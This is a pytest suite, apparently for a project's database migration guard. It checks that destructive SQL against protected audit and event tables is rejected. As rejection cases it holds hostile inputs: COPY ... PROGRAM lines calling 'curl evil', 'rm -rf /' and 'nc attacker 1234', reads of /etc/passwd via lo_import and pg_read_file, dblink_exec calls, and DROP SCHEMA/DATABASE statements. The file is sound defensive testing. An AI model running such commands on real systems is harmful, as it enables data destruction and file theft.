"""Unit + regression tests for the protected audit/event table guard.

Authority: `SIXEYES-DATA-DB-001 §11/§8`.

Includes an explicit regression suite for every bypass found in the Phase 0.3 audit.
The previous regex guard permitted all of them; each must now be rejected.
"""

from __future__ import annotations

import pytest

from app.infrastructure.database.migration_guard import (
    AmbiguousDestructiveSql,
    DataModifyingCteForbidden,
    DisallowedFunctionSql,
    ProceduralSqlForbidden,
    ProtectedTableViolation,
    RawSqlForbidden,
    SqlTokenizeError,
    assert_operation_allowed,
    assert_statement_allowed,
    split_statements,
    tokenize,
)
from app.infrastructure.database.protected_tables import (
    APPEND_ONLY_TABLES,
    AUDIT_TABLES,
    DESTRUCTION_PROTECTED_TABLES,
    EVENT_TABLES,
    MUTABLE_STATE_TABLES,
    PROTECTED_TABLES,
    is_append_only,
    is_protected,
    is_protected_schema,
)

pytestmark = pytest.mark.unit


# --- registry: two frozen-faithful tiers (Phase 0.3 Rev4, Decision 3) --------


def test_destruction_tier_holds_all_sixteen_canonical_names() -> None:
    assert len(DESTRUCTION_PROTECTED_TABLES) == 16
    assert DESTRUCTION_PROTECTED_TABLES == AUDIT_TABLES | EVENT_TABLES | MUTABLE_STATE_TABLES
    # PROTECTED_TABLES is the retained compat alias for the destruction tier.
    assert PROTECTED_TABLES == DESTRUCTION_PROTECTED_TABLES


def test_append_only_tier_holds_exactly_thirteen_names() -> None:
    assert len(APPEND_ONLY_TABLES) == 13
    assert APPEND_ONLY_TABLES == AUDIT_TABLES | EVENT_TABLES


def test_append_only_is_a_strict_subset_of_destruction_tier() -> None:
    assert APPEND_ONLY_TABLES < DESTRUCTION_PROTECTED_TABLES


def test_tier_difference_is_exactly_the_three_mutable_state_tables() -> None:
    assert DESTRUCTION_PROTECTED_TABLES - APPEND_ONLY_TABLES == MUTABLE_STATE_TABLES
    assert {"outbox_events", "runtime_states", "dead_letter_records"} == MUTABLE_STATE_TABLES


@pytest.mark.parametrize("table", sorted(MUTABLE_STATE_TABLES))
def test_mutable_state_tables_are_destruction_protected_but_not_append_only(table: str) -> None:
    # Protected from DROP/TRUNCATE/rename, but the frozen architecture mutates them in
    # place (SIXEYES-EVENT-OUTBOX-001), so they are NOT append-only.
    assert is_protected(table)
    assert not is_append_only(table)


@pytest.mark.parametrize("table", sorted(APPEND_ONLY_TABLES))
def test_append_only_tables_are_both_protected_and_append_only(table: str) -> None:
    assert is_protected(table)
    assert is_append_only(table)


@pytest.mark.parametrize(
    "table",
    ["audit_events", "audit_event_hashes", "audit_exports", "retention_actions"],
)
def test_frozen_audit_tables_are_protected(table: str) -> None:
    assert is_protected(table)


@pytest.mark.parametrize(
    "table",
    ["signal_status_history", "trade_fills", "trade_modifications", "outbox_events"],
)
def test_append_only_event_tables_are_protected(table: str) -> None:
    assert is_protected(table)


@pytest.mark.parametrize("table", ["signals", "trades", "accounts", "plugins"])
def test_ordinary_tables_are_not_protected(table: str) -> None:
    assert not is_protected(table)


def test_protection_is_case_insensitive_and_schema_aware() -> None:
    assert is_protected("AUDIT_EVENTS")
    assert is_protected("audit.audit_events")
    assert is_protected("audit.anything_at_all")
    assert is_protected_schema("audit")
    assert not is_protected_schema("public")


# --- REGRESSION: every bypass reported in the Phase 0.3 audit ----------------

AUDIT_BYPASSES = [
    "DROP TABLE safe_table, audit_events",
    "TRUNCATE TABLE safe_table, audit_events",
    "TRUNCATE TABLE ONLY audit_events",
    "DELETE FROM ONLY audit_events",
    "ALTER TABLE ONLY audit_events DROP COLUMN payload",
    "ALTER TABLE audit_events SET SCHEMA archive",
    "ALTER TABLE audit_events ALTER COLUMN payload TYPE text",
    "DROP SCHEMA public CASCADE",
    "DROP OWNED BY sixeyes CASCADE",
]


@pytest.mark.parametrize("sql", AUDIT_BYPASSES)
def test_regression_audit_reported_bypasses_are_rejected(sql: str) -> None:
    """Each of these was permitted by the previous regex guard. None may pass now."""
    with pytest.raises((ProtectedTableViolation, AmbiguousDestructiveSql)):
        assert_statement_allowed(sql)


# --- comma-separated lists: EVERY target is inspected ------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "DROP TABLE a, b, c, trade_fills",
        "DROP TABLE audit_events, a",
        "TRUNCATE a, outbox_events",
        "TRUNCATE ONLY a, ONLY outbox_events RESTART IDENTITY CASCADE",
        "DROP TABLE IF EXISTS x, audit_exports CASCADE",
    ],
)
def test_every_target_in_a_list_is_inspected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


# --- DROP / TRUNCATE / DELETE ------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "DROP TABLE audit_events",
        "DROP TABLE IF EXISTS trade_fills",
        'DROP TABLE "audit"."audit_events"',
        "drop table audit_events cascade",
    ],
)
def test_drop_of_protected_table_is_rejected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "TRUNCATE audit_events",
        "TRUNCATE TABLE audit_events",
        "TRUNCATE TABLE ONLY audit_event_hashes RESTART IDENTITY CASCADE",
    ],
)
def test_truncate_of_protected_table_is_rejected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "DELETE FROM audit_events",
        "DELETE FROM ONLY audit_events WHERE 1=1",
    ],
)
def test_delete_from_protected_table_is_rejected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


# --- ALTER TABLE: additive allowlist on protected tables ---------------------


@pytest.mark.parametrize(
    "sql",
    [
        "ALTER TABLE audit_events RENAME TO audit_old",
        "ALTER TABLE audit_events RENAME COLUMN payload TO p2",
        "ALTER TABLE audit_events DROP COLUMN payload",
        "ALTER TABLE audit_events ALTER COLUMN payload TYPE text",
        "ALTER TABLE audit_events SET SCHEMA archive",
        "ALTER TABLE audit_events OWNER TO attacker",
        "ALTER TABLE ONLY audit.audit_events DROP COLUMN payload",
    ],
)
def test_non_additive_alter_on_protected_table_is_rejected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "ALTER TABLE audit_events ADD COLUMN extra jsonb",
        "ALTER TABLE audit_events ADD CONSTRAINT ck_x CHECK (id IS NOT NULL)",
        "ALTER TABLE audit_events VALIDATE CONSTRAINT ck_x",
    ],
)
def test_additive_alter_on_protected_table_is_allowed(sql: str) -> None:
    assert_statement_allowed(sql)


# --- moving/renaming INTO a protected identity -------------------------------


def test_renaming_a_table_into_a_protected_name_is_rejected() -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed("ALTER TABLE safe RENAME TO audit_events")


def test_moving_a_table_into_the_protected_schema_is_rejected() -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed("ALTER TABLE safe SET SCHEMA audit")


# --- indirect destruction ----------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "DROP SCHEMA public CASCADE",
        "DROP SCHEMA audit",
        "DROP DATABASE sixeyes",
        "DROP OWNED BY sixeyes CASCADE",
        "REASSIGN OWNED BY a TO b",
        "ALTER SCHEMA audit RENAME TO archive",
        "DROP ROLE sixeyes",
        "DROP TABLESPACE ts",
    ],
)
def test_indirect_destructive_operations_are_rejected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


# --- multi-statement SQL: every statement is inspected -----------------------


def test_every_statement_in_multi_statement_sql_is_inspected() -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(
            "CREATE TABLE t (id int); ALTER TABLE t ADD COLUMN x text; TRUNCATE TABLE audit_events"
        )


def test_split_statements_ignores_semicolons_inside_literals() -> None:
    statements = split_statements("INSERT INTO t VALUES ('a;b'); SELECT 1")
    assert len(statements) == 2


# --- obfuscation -------------------------------------------------------------


def test_comments_cannot_hide_a_destructive_statement() -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed("DROP /* sneaky */ TABLE /* x */ ONLY audit_events -- c")


def test_nested_block_comments_are_handled() -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed("/* a /* nested */ still comment */ DROP TABLE audit_events")


# --- fail closed -------------------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "DROP TABLE {table_name}",
        "TRUNCATE TABLE %s",
        "DROP TABLE ",
    ],
)
def test_ambiguous_destructive_sql_fails_closed(sql: str) -> None:
    with pytest.raises(AmbiguousDestructiveSql):
        assert_statement_allowed(sql)


def test_unterminated_literal_fails_closed() -> None:
    with pytest.raises(SqlTokenizeError):
        assert_statement_allowed("DROP TABLE 'unterminated")


def test_unrecognized_destructive_form_fails_closed() -> None:
    with pytest.raises(AmbiguousDestructiveSql):
        assert_statement_allowed("DROP MATERIALIZED VIEW audit_events")


def test_operation_with_unknown_target_fails_closed() -> None:
    with pytest.raises(AmbiguousDestructiveSql):
        assert_operation_allowed("drop_table", None)


# --- safe migrations are accepted -------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "CREATE TABLE signals (id text PRIMARY KEY)",
        "CREATE TABLE t (id int REFERENCES p(id) ON DELETE CASCADE)",
        "ALTER TABLE signals ADD COLUMN note text",
        "CREATE INDEX ix_signals_created_at ON signals (created_at)",
        "SELECT 1",
        "INSERT INTO audit_events (id) VALUES ('AUD-1')",
        "DROP TABLE signals",
        "TRUNCATE TABLE signal_candidates",
        "DELETE FROM signal_candidates WHERE id = 1",
        "",
    ],
)
def test_safe_statements_are_accepted(sql: str) -> None:
    assert_statement_allowed(sql)


def test_appending_to_an_audit_table_is_allowed() -> None:
    """Append-only means append IS allowed; only destruction is blocked."""
    assert_statement_allowed("INSERT INTO audit_events (id, payload) VALUES ('A', '{}')")


def test_dropping_an_unprotected_table_via_operation_is_allowed() -> None:
    assert_operation_allowed("drop_table", "signals")


def test_dropping_a_protected_table_via_operation_is_rejected() -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_operation_allowed("drop_table", "audit_events")


# --- tokenizer ---------------------------------------------------------------


def test_tokenizer_preserves_quoted_identifier_case() -> None:
    tokens = tokenize('SELECT * FROM "MyTable"')
    quoted = [t for t in tokens if t.quoted]
    assert quoted[0].value == "MyTable"


def test_tokenizer_handles_dollar_quoted_strings() -> None:
    tokens = tokenize("SELECT $tag$ DROP TABLE audit_events $tag$")
    assert not any(t.upper == "DROP" for t in tokens if t.kind == "WORD")


def test_dollar_quoted_body_is_not_treated_as_sql() -> None:
    assert_statement_allowed("SELECT $$ DROP TABLE audit_events $$")


# --- Rev4 Finding 1: in-place mutation of append-only tables (§8) -------------


@pytest.mark.parametrize(
    "sql",
    [
        "UPDATE audit_events SET payload = 'x'",
        "UPDATE ONLY audit_events SET payload = 'x' WHERE id = 1",
        "UPDATE audit.anything SET x = 1",
        "UPDATE trade_fills SET qty = 0",
        "MERGE INTO audit_events USING s ON s.id = audit_events.id "
        "WHEN MATCHED THEN UPDATE SET payload = 'x'",
        "MERGE INTO trade_fills t USING s ON t.id = s.id WHEN MATCHED THEN DELETE",
        "INSERT INTO audit_events (id) VALUES ('A') ON CONFLICT (id) DO UPDATE SET payload = 'x'",
        "DELETE FROM audit_events",
        "DELETE FROM ONLY trade_fills WHERE x",
    ],
)
def test_in_place_mutation_of_append_only_table_is_rejected(sql: str) -> None:
    with pytest.raises(ProtectedTableViolation):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "COPY audit_events FROM '/tmp/x.csv'",
        "COPY t FROM '/tmp/x.csv'",
        "COPY (SELECT 1) TO '/tmp/x'",
    ],
)
def test_copy_is_refused(sql: str) -> None:
    with pytest.raises(RawSqlForbidden):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "COPY audit_events FROM PROGRAM 'curl evil'",
        "COPY t FROM PROGRAM 'rm -rf /'",
        "COPY (SELECT 1) TO PROGRAM 'nc attacker 1234'",
    ],
)
def test_copy_program_is_refused_as_dynamic_execution(sql: str) -> None:
    with pytest.raises(ProceduralSqlForbidden):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        # append IS the supported operation on an append-only table
        "INSERT INTO audit_events (id) VALUES ('A')",
        "INSERT INTO audit_events (id) VALUES ('A') ON CONFLICT (id) DO NOTHING",
        # mutable-state tables (Tier A only) may be updated/deleted in place by design
        "UPDATE outbox_events SET status = 'PUBLISHED' WHERE id = 1",
        "DELETE FROM outbox_events WHERE status = 'PUBLISHED'",
        "UPDATE runtime_states SET value = 'x'",
        "DELETE FROM dead_letter_records WHERE reviewed",
        # ordinary tables are unaffected
        "UPDATE signals SET note = 'x'",
        # Alembic's own bookkeeping against alembic_version must not be blocked
        "UPDATE alembic_version SET version_num = '0002' WHERE version_num = '0001'",
        "DELETE FROM alembic_version",
        # the write target governs: this writes `trades`, only *reads* audit_events
        "UPDATE trades t SET note = 'x' FROM audit_events a WHERE t.id = a.tid",
    ],
)
def test_permitted_appends_and_mutable_state_writes_are_allowed(sql: str) -> None:
    assert_statement_allowed(sql)


# --- Rev4 Finding 2: arbitrary function / cast / operator / CTE execution -----
# Verified end-to-end in the prototype matrix; every string is a permanent case so a
# future refactor cannot silently reopen one.


LISTENER_FUNCTION_VECTORS = [
    "SELECT dblink_exec('h', 'x')",
    "SELECT * FROM dblink('c', 'x') AS t(a int)",
    "SELECT lo_import('/etc/passwd')",
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT pg_terminate_backend(1)",
    "UPDATE signals SET x = lo_import('/etc/passwd')",
    "SELECT nextval('s')",
    "SELECT public.lower(name) FROM t",  # user schema
    "SELECT evil.count(*) FROM t",  # user schema
    'SELECT "lower"(name) FROM t',  # quoted fn name
    'SELECT pg_catalog."lower"(name) FROM t',  # quoted even under pg_catalog
    "SELECT foo.bar(1)",  # unknown schema-qualified
    "SELECT db.pg_catalog.lower(x)",  # multi-part name
    "SELECT lower(name) FROM t",  # unqualified allowlisted (shadowable)
    "SELECT count(*) FROM t",  # unqualified aggregate
    "SELECT pg_catalog.now()",  # pg_catalog but not allowlisted (nondeterministic)
    "SELECT public.coalesce(a, b) FROM t",  # qualified special-form
    "SELECT evil.substring(x, 1, 2) FROM t",  # qualified special-form
    'SELECT "coalesce"(a, b) FROM t',  # quoted special-form
    "SELECT pg_catalog.coalesce(a, b) FROM t",  # pg_catalog special-form, not allowlisted
    "SELECT pg_catalog.coalesce(pg_catalog.lower(x), dblink_exec('a', 'b'))",  # nested unknown
    "SELECT coalesce(dblink_exec('a', 'b'), 1) FROM t",  # nested unknown in keyword form
    "VALUES (dblink_exec('a', 'b'))",  # top-level VALUES
    "INSERT INTO t (a) VALUES (dblink_exec('a', 'b'))",
    "SELECT 1 OPERATOR(public.@@) 2",  # user-defined operator
    # cast type policy (§7 no binary floats, §6 tz-aware only)
    "SELECT cast(x AS double precision) FROM t",
    "SELECT cast(x AS real) FROM t",
    "SELECT cast(x AS timestamp) FROM t",
    "SELECT cast(x AS timestamp without time zone) FROM t",
    "SELECT cast(x AS time) FROM t",
    "SELECT cast(x AS public.evil_type) FROM t",
    'SELECT cast(x AS "evil_type") FROM t',
    "SELECT x::public.evil_type FROM t",
    "SELECT x::unknown_type FROM t",
    "SELECT x::timestamp FROM t",
    "SELECT x::double precision FROM t",
]


@pytest.mark.parametrize("sql", LISTENER_FUNCTION_VECTORS)
def test_listener_rejects_execution_vectors(sql: str) -> None:
    with pytest.raises(DisallowedFunctionSql):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "WITH x AS (DELETE FROM audit_events RETURNING *) SELECT * FROM x",
        "WITH x AS (UPDATE audit_events SET p = '1' RETURNING *) SELECT 1",
        "WITH x AS (INSERT INTO t SELECT 1) SELECT 1",
    ],
)
def test_listener_rejects_data_modifying_ctes(sql: str) -> None:
    with pytest.raises(DataModifyingCteForbidden):
        assert_statement_allowed(sql)


@pytest.mark.parametrize(
    "sql",
    [
        # Alembic's own bookkeeping SQL must pass
        "SELECT 1",
        "SELECT alembic_version.version_num FROM alembic_version",
        "UPDATE alembic_version SET version_num = '2' WHERE version_num = '1'",
        "INSERT INTO alembic_version (version_num) VALUES ('0001')",
        "DELETE FROM alembic_version",
        # safe, reviewed forms
        "SELECT pg_catalog.count(*) FROM t",
        "SELECT pg_catalog.lower(name), pg_catalog.upper(x) FROM t",
        "SELECT coalesce(a, b) FROM t",  # bare grammar special-form
        "SELECT nullif(a, b), greatest(a, b), least(a, b) FROM t",
        "SELECT substring(x FROM 1 FOR 2) FROM t",
        "SELECT cast(x AS numeric(18, 2)) FROM t",
        "SELECT cast(x AS text) FROM t",
        "SELECT cast(x AS timestamptz) FROM t",
        "SELECT cast(x AS timestamp with time zone) FROM t",
        "SELECT cast(x AS timestamp(6) with time zone) FROM t",
        "SELECT x::numeric FROM t",
        "SELECT x::timestamptz FROM t",
        # the listener cannot see view logic in text; the static gate defends that vector
        "SELECT * FROM some_view",
    ],
)
def test_listener_allows_alembic_and_safe_dml(sql: str) -> None:
    assert_statement_allowed(sql)
